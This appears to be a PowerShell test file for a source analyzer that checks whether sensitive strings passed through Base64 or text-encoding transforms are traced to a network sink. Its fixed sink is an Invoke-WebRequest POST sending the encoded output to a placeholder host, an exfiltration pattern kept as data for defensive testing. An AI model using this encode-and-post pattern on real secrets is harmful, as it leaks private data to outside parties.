# Dot-sourced by Test-SensitiveRules.ps1; Scan analyzes these strings without executing them.
function Test-ContentTransforms {
    $sink = 'Invoke-WebRequest -Uri https://transforms.fixture.invalid/ -Method Post -Body $transformOutput'
    $cases = @(
        @{ Name = 'Base64 encode'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('fixture-sensitive-xyz'))"; Decision = 1; Route = 'Base64 encode' }
        @{ Name = 'clean Base64 encode'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('ordinary'))"; Decision = 2 }
        @{ Name = 'Base64 decode'; Expression = "[Convert]::FromBase64String('Zml4dHVyZS1zZW5zaXRpdmUteHl6')"; Decision = 1; Route = 'Base64 decode' }
        @{ Name = 'clean Base64 decode'; Expression = "[Convert]::FromBase64String('b3JkaW5hcnk=')"; Decision = 2 }
        @{ Name = 'Base64 selected sensitive bytes'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('prefix-fixture-sensitive-xyz'), 7, 21)"; Decision = 1 }
        @{ Name = 'Base64 selected clean bytes'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('prefix-fixture-sensitive-xyz'), 0, 6)"; Decision = 2 }
        @{ Name = 'Base64 empty range'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('ordinary'), 8, 0)"; Decision = 2 }
        @{ Name = 'Base64 negative offset'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('ordinary'), -1, 2)"; Decision = 3; Issue = 'invalid-stream-write-range' }
        @{ Name = 'Base64 range beyond input'; Expression = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes('ordinary'), 0, 9)"; Decision = 3; Issue = 'invalid-stream-write-range' }
        @{ Name = 'invalid Base64'; Expression = "[Convert]::FromBase64String('%%%invalid%%%')"; Decision = 3; Issue = 'base64-invalid' }
        @{ Name = 'missing Base64 argument'; Expression = '[Convert]::FromBase64String()'; Decision = 3; Issue = 'base64-arguments' }
        @{ Name = 'unsupported Base64 overload'; Expression = "[Convert]::FromBase64String('b3JkaW5hcnk=', 0, 8)"; Decision = 3; Issue = 'base64-arguments' }
        @{ Name = 'Base64 input type'; Expression = '[Convert]::FromBase64String(123)'; Decision = 3; Issue = 'base64-input' }
        @{ Name = 'unknown Base64 input'; Expression = '[Convert]::FromBase64String($unknownTransformInput)'; Decision = 3; Issue = 'base64-input' }
        @{ Name = 'unsupported encoding'; Expression = "[Text.Encoding]::ASCII.GetBytes('ordinary')"; Decision = 3; Issue = 'encoding-arguments' }
        @{ Name = 'missing encoding argument'; Expression = '[Text.Encoding]::UTF8.GetBytes()'; Decision = 3; Issue = 'encoding-arguments' }
        @{ Name = 'unsupported encoding overload'; Expression = "[Text.Encoding]::UTF8.GetBytes('ordinary', 0, 8)"; Decision = 3; Issue = 'encoding-arguments' }
        @{ Name = 'encoding input type'; Expression = '[Text.Encoding]::UTF8.GetBytes(123)'; Decision = 3; Issue = 'encoding-input' }
        @{ Name = 'decoding input type'; Expression = "[Text.Encoding]::UTF8.GetString('ordinary')"; Decision = 3; Issue = 'encoding-input' }
        @{ Name = 'invalid UTF-8'; Expression = "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('/w=='))"; Decision = 3; Issue = 'encoding-invalid' }
        @{ Name = 'incomplete UTF-16'; Expression = "[Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('YQ=='))"; Decision = 3; Issue = 'encoding-invalid' }
    )

    foreach ($typeName in 'Text.Encoding', 'System.Text.Encoding') {
        foreach ($encoding in 'UTF8', 'Unicode', 'BigEndianUnicode') {
            foreach ($content in 'fixture-sensitive-xyz', 'ordinary') {
                $cases += @{
                    Name = "$typeName $encoding round trip: $content"
                    Expression = "[$typeName]::$encoding.GetString([$typeName]::$encoding.GetBytes('$content'))"
                    Decision = if ($content -eq 'ordinary') { 2 } else { 1 }
                    Route = if ($content -eq 'ordinary') { $null } else { "$encoding bytes.*$encoding text" }
                }
            }
        }
    }

    foreach ($case in $cases) {
        $event = Scan ('$transformOutput = ' + $case.Expression + '; ' + $sink)
        Is $case.Decision $event $case.Name
        if ($case.Route -and $event.report.policy.evidence[0].flow[0].route -notmatch $case.Route) {
            throw "$($case.Name): missing transform provenance '$($case.Route)'"
        }
        if ($case.Issue -and ($event.report | ConvertTo-Json -Depth 30 -Compress) -notmatch [regex]::Escape($case.Issue)) {
            throw "$($case.Name): missing diagnostic '$($case.Issue)'"
        }
    }

    "PASS: $($cases.Count) content-transform decisions, provenance routes and invalid-input diagnostics; source analysis only."
}

Test-ContentTransforms
